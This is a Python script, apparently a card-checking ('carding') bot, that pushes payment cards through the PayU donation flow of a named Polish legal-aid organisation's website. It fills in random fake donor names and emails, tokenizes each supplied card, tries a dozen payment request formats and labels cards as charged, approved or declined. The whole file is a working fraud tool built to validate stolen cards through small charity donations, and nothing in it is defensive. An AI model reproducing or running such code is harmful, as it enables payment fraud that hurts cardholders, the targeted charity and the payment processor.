#!/usr/bin/env python3
"""
payu_checker.py — PayU checker for interwencjaprawna.pl.
Bot-compatible: check(card) returns {outcome, status, code, message, card, raw_response}.
"""
import sys
import re
import json
import time
import random
import string
import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

DONATE_URL = "https://interwencjaprawna.pl/en/get-involved/donate/"
AJAX_URL = "https://interwencjaprawna.pl/wp-admin/admin-ajax.php"

FIRST_NAMES = ["John", "Jane", "Michael", "Emily", "David", "Sarah"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia"]
EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "outlook.com", "protonmail.com"]


def _rand_str(n=10):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))

def _rand_email():
    return f"{_rand_str(random.randint(7, 12))}@{random.choice(EMAIL_DOMAINS)}"

def _rand_name():
    return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)

def _mask(card):
    s = "".join(c for c in (card or "") if c.isdigit())
    if len(s) < 10:
        return "*" * len(s)
    return s[:6] + "*" * (len(s) - 10) + s[-4:]

def parse_card(raw):
    parts = [p.strip() for p in raw.strip().replace("/", "|").replace(":", "|").split("|")]
    if len(parts) != 4:
        raise ValueError("format: cc|mm|yy|cvv")
    n, m, y, c = parts
    n = re.sub(r"\D", "", n)
    if len(y) == 2:
        y = "20" + y
    return n, m.zfill(2), y, c

def step1_get_form(session):
    r = session.get(DONATE_URL, headers={
        "user-agent": UA,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    }, timeout=30, verify=False)
    if r.status_code != 200:
        raise Exception(f"page HTTP {r.status_code}")
    return r.text

def step2_ajax_submit(session, amount="1"):
    first, last = _rand_name()
    email = _rand_email()
    form_serialized = urlencode({
        "amount": amount, "custom_amount": "",
        "email": email, "first_name": first, "last_name": last,
    })
    payload = {"action": "payufs_process_custom_request", "form": form_serialized}
    headers = {
        "user-agent": UA, "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "x-requested-with": "XMLHttpRequest",
        "origin": "https://interwencjaprawna.pl",
        "referer": DONATE_URL,
    }
    r = session.post(AJAX_URL, data=payload, headers=headers,
                     timeout=30, verify=False, allow_redirects=False)
    if r.status_code != 200:
        raise Exception(f"ajax HTTP {r.status_code}")
    try:
        data = r.json()
    except Exception:
        raise Exception(f"ajax not JSON: {r.text[:200]}")
    if not data.get("success"):
        raise Exception(f"ajax success=false: {str(data.get('message', ''))[:200]}")
    msg = data.get("message", "")
    if not msg:
        raise Exception("ajax message empty")
    return msg, first, last, email

def step3_parse_payu_form(html_form):
    am = re.search(r'<form[^>]*action\s*=\s*["\']([^"\']+)["\']', html_form, re.I)
    if not am:
        raise Exception("no form action")
    action = am.group(1).replace("&amp;", "&").strip()
    fields = {}
    for inp in re.finditer(r'<input\b[^>]*>', html_form, re.I):
        tag = inp.group(0)
        nm = re.search(r'name\s*=\s*["\']([^"\']+)["\']', tag, re.I)
        vm = re.search(r'value\s*=\s*["\']([^"\']*)["\']', tag, re.I)
        if nm:
            v = vm.group(1) if vm else ""
            v = (v.replace("&amp;", "&").replace("&lt;", "<")
                  .replace("&gt;", ">").replace("&quot;", '"'))
            fields[nm.group(1)] = v
    return action, fields

def step4_post_payu(session, action, fields):
    headers = {
        "user-agent": UA,
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://interwencjaprawna.pl",
        "referer": DONATE_URL,
    }
    r = session.post(action, data=urlencode(fields), headers=headers,
                     timeout=30, verify=False, allow_redirects=True)
    q = parse_qs(urlparse(r.url).query)
    order_id = q.get("orderId", [""])[0]
    token = q.get("token", [""])[0]
    if not order_id or not token:
        raise Exception("no orderId/token")
    return order_id, token

def step5_payu_api(session, order_id, token, card):
    n, m, y, c = parse_card(card)
    bearer = token
    h = {"accept": "*/*", "authorization": f"Bearer {bearer}",
         "referer": f"https://secure.payu.com/pay/?orderId={order_id}&token={token}",
         "user-agent": UA}
    r = session.get(f"https://secure.payu.com/api/front/orders/{order_id}",
                    headers=h, timeout=30, verify=False)

    pos_id, amount, currency = "PAYU S.A.", 100, "PLN"
    if r.status_code == 200:
        try:
            od = r.json()
            pos_id = od.get("posId") or pos_id
            amount = od.get("amount") or amount
            currency = od.get("currency") or currency
        except:
            pass

    h2 = {"accept": "*/*", "authorization": f"Bearer {bearer}",
          "content-type": "application/json", "origin": "https://secure.payu.com",
          "referer": f"https://secure.payu.com/pay/?orderId={order_id}&token={token}",
          "user-agent": UA}
    body = {"posId": pos_id, "type": "SINGLE",
            "card": {"number": n, "cvv": c,
                     "expirationMonth": m, "expirationYear": y}}
    r = session.post("https://secure.payu.com/api/front/tokens",
                     headers=h2, json=body, timeout=30, verify=False)

    if r.status_code != 200:
        return {"outcome": "declined", "status": "DECLINED",
                "code": "TOKENIZE_FAIL",
                "message": f"tokenize HTTP {r.status_code}"}

    try: card_token = r.json().get("value")
    except: card_token = None
    if not card_token:
        return {"outcome": "declined", "status": "DECLINED",
                "code": "TOKENIZE_DECLINED", "message": "no card token"}

    first, last = _rand_name()
    email = _rand_email()
    masked = f"{n[:6]}******{n[-4:]}"
    h3 = {"accept": "*/*", "authorization": f"Bearer {bearer}",
          "content-type": "application/json", "origin": "https://secure.payu.com",
          "referer": f"https://secure.payu.com/pay/?orderId={order_id}&token={token}",
          "user-agent": UA}

    base_body = {
        "email": email, "firstName": first, "lastName": last,
        "currency": currency, "amount": amount,
        "metadata": {"cardInputTime": random.randint(1000, 5000)},
        "redirectUrl": f"https://secure.payu.com/pay/?orderId={order_id}&token=%token%",
        "browserData": {
            "screenWidth": 1920, "javaEnabled": False,
            "timezoneOffset": -60, "screenHeight": 1080,
            "userAgent": UA, "colorDepth": 24, "language": "en",
            "challengeWindowSize": "04",
        },
        "language": "en", "invoice": None,
    }

    pay_formats = [
        ("F1_value", {**base_body, "payMethod": {"type": "c", "value": card_token, "cardDetails": {"maskedCardNumber": masked}}}),
        ("F2_authCode", {**base_body, "payMethod": {"type": "c", "authorizationCode": card_token, "cardDetails": {"maskedCardNumber": masked}}}),
        ("F3_cardToken", {**base_body, "payMethod": {"type": "c", "cardToken": card_token, "cardDetails": {"maskedCardNumber": masked}}}),
        ("F5_token", {**base_body, "payMethod": {"type": "c", "token": card_token, "cardDetails": {"maskedCardNumber": masked}}}),
        ("F6_token_nodetails", {**base_body, "payMethod": {"type": "c", "token": card_token}}),
        ("F7_card_value", {**base_body, "payMethod": {"type": "card", "value": card_token}}),
        ("F8_CARD_value", {**base_body, "payMethod": {"type": "CARD", "value": card_token}}),
        ("F9_both", {**base_body, "payMethod": {"type": "c", "authorizationCode": card_token, "token": card_token, "value": card_token, "cardDetails": {"maskedCardNumber": masked}}}),
        ("F10_minimal", {"email": email, "firstName": first, "lastName": last, "currency": currency, "amount": amount, "payMethod": {"type": "c", "value": card_token}, "redirectUrl": f"https://secure.payu.com/pay/?orderId={order_id}&token=%token%", "language": "en"}),
        ("F11_bd_str", {**base_body, "payMethod": {"type": "c", "value": card_token}, "browserData": json.dumps(base_body["browserData"])}),
        ("F12_array", {**base_body, "payMethod": [{"type": "c", "value": card_token}]}),
        ("F13_token_value", {**base_body, "payMethod": {"type": "c", "token": card_token, "value": card_token}}),
    ]

    r = None
    used_format = ""
    all_errors = []

    for fmt_name, pay_body in pay_formats:
        try:
            r = session.post(f"https://secure.payu.com/api/front/orders/{order_id}/payments",
                             headers=h3, json=pay_body, timeout=30, verify=False)
            if r.status_code == 200:
                used_format = fmt_name
                break
            err_txt = r.text if r.text else ""
            all_errors.append(f"{fmt_name}:{r.status_code}:{err_txt[:80]}")
        except Exception as e:
            all_errors.append(f"{fmt_name}:EXC")
            r = None

    if r is None or r.status_code != 200:
        return {"outcome": "error", "status": "ERROR",
                "code": "PAYMENT_FAIL", "message": "all formats failed: " + " | ".join(all_errors[:3])}

    continue_url = None
    try:
        pj = r.json()
        if pj.get("continueUrl") and pj.get("errorCode") is None:
            continue_url = pj["continueUrl"]
    except:
        pass

    h4 = {"accept": "*/*", "authorization": f"Bearer {bearer}",
          "referer": f"https://secure.payu.com/pay/?orderId={order_id}&token={token}",
          "user-agent": UA}
    last_status = None
    for i in range(8):
        time.sleep(3)
        r = session.get(f"https://secure.payu.com/api/front/orders/{order_id}/status",
                        headers=h4, timeout=30, verify=False)
        if r.status_code == 200:
            try:
                sd = r.json()
                val = sd.get("value", "") or ""
                cat = sd.get("category", "") or ""
                last_status = sd
                if cat in ("NEW", "IN_PROGRESS") and i < 7:
                    continue
                return _classify(val, cat)
            except:
                pass

    if continue_url:
        return {"outcome": "approved", "status": "APPROVED",
                "code": "3DS_REQUIRED", "message": "3DS required"}
    if last_status:
        return _classify(last_status.get("value") or "", last_status.get("category") or "")
    return {"outcome": "error", "status": "ERROR", "code": "NO_STATUS", "message": "no status"}

def _classify(val, cat):
    v = (val or "").upper()
    c = (cat or "").upper()
    if "AUTHORIZED" in v and "3DS_NOT_AUTHORIZED" not in v:
        return {"outcome": "charged", "status": "CHARGED", "code": "AUTHORIZED", "message": "Payment authorized"}
    if c in ("SUCCESS", "COMPLETED"):
        return {"outcome": "charged", "status": "CHARGED", "code": "SUCCESS", "message": "Payment successful"}
    if "INSUFFICIENT" in v:
        return {"outcome": "approved", "status": "APPROVED", "code": "INSUFFICIENT_FUNDS", "message": "Insufficient funds"}
    if "3DS" in v:
        return {"outcome": "approved", "status": "APPROVED", "code": "3DS_REQUIRED", "message": "3DS required"}
    if "NOT_ACCEPTED" in v:
        return {"outcome": "declined", "status": "DECLINED", "code": "NOT_ACCEPTED", "message": "Card not accepted"}
    if "REFUSED" in v:
        return {"outcome": "declined", "status": "DECLINED", "code": "REFUSED_BY_ISSUER", "message": "Bank refused"}
    if "DECLINED" in v or "FAILED" in v:
        return {"outcome": "declined", "status": "DECLINED", "code": "DECLINED", "message": "Declined"}
    if c == "NEW":
        return {"outcome": "error", "status": "ERROR", "code": "NEW", "message": "order not initiated"}
    if c == "ERROR":
        return {"outcome": "declined", "status": "DECLINED", "code": "ERROR", "message": (v or "error")[:120]}
    return {"outcome": "declined", "status": "DECLINED", "code": "UNKNOWN", "message": (val or "no status")[:120]}

def check(card, amount="1"):
    t0 = time.time()
    session = requests.Session()
    session.verify = False
    try:
        step1_get_form(session)
        html_form, _, _, _ = step2_ajax_submit(session, amount)
        action, fields = step3_parse_payu_form(html_form)
        order_id, token = step4_post_payu(session, action, fields)
        result = step5_payu_api(session, order_id, token, card)
        result["card"] = _mask(card)
        result["amount_inr"] = int(amount) if amount.isdigit() else 1
        result["currency"] = "PLN"
        result["elapsed"] = round(time.time() - t0, 2)
        result["raw_response"] = {"order_id": order_id}
        if "status_text" not in result:
            result["status_text"] = result.get("status", "UNKNOWN")
        return result
    except Exception as e:
        return {
            "outcome": "error", "status": "ERROR", "status_text": "ERROR",
            "code": "EXCEPTION", "message": str(e)[:200],
            "card": _mask(card), "amount_inr": 1, "currency": "PLN",
            "elapsed": round(time.time() - t0, 2), "raw_response": {},
        }